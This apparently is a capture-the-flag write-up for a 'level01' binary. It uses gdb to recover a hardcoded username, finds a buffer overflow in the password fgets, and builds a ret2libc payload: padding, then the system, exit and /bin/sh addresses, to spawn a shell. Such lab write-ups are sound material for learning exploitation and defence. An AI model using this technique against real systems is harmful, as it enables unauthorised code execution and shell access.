Same procedure

```bash
start
disassemble main
```

By running the program we see it asks for a username, then we try to go to code to see where does it check the user.

we see it calls 'verify_user_name'

```bash
disassemble verify_user_name
```

we see so clear

```bash
disassemble verify_user_name

   0x0804848b <+39>:    repz cmpsb %es:(%edi),%ds:(%esi)
```

we breakpoint into it to see the content of both, edi and esi (x/s $edi) and we see edi value is -> 'dat_wil'

That's correct, is the user.

We repeat procedure to check password. And we just see pwd is 'admin' -> but this doesn't seem to work.

Checking code further, even being able to sort the pwd stuff, there's no way of doing anyting.

I assume it should be a segfault exploit.

And of course, by introducing long password it explodes.

And before doing the fgets() of the pwd, we see this:
```bash
disassemble main

0x08048565 <+149>:   movl   $0x64,0x4(%esp)
```
So it's doing fgets of 100.

I'll simply run it with gdb to know where it explodes

by luck (literal) I just discovered that 'eeea' is the address it's exploding, so there we can introduce our shellcode to execute.

```
dadsadasdasdasdsadasdasdasdasdadsadasdasdasdsadasdasdasdasdadsateteteteteteteteteeea
```

now we need to build the shellcode. let's try going through the libraries our bin is linked with.

So now we need to search for system and exit, as we'll want to do system(); exit();

so we just start gdb and query for system direction

```
gdb ./level01
p system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>
p exit
$2 = {<text variable, no debug info>} 0xf7e5eb70 <exit>
```

Then, we search where is placed the libc linked to our binary on runtime
```
start
info proc mappings
        0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so
        0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
        0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
        0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so
```

Now we simply go to search for /bin/sh offset into the libc
```
strings -a -tx /lib32/libc.so.6 | grep /bin/sh
 15d7ec /bin/sh
```

So we know that we have to add 0xf7e2c000 + 15d7ec and we got the direction of /bin/sh.

Now we just have to add:
1. username + \n
2. trash chars until the SEGV direction
3. system direction 0xf7e6aed0
4. exit direction 0xf7e5eb70
5. /bin/sh direction 0xf7f897ec

And we got it!
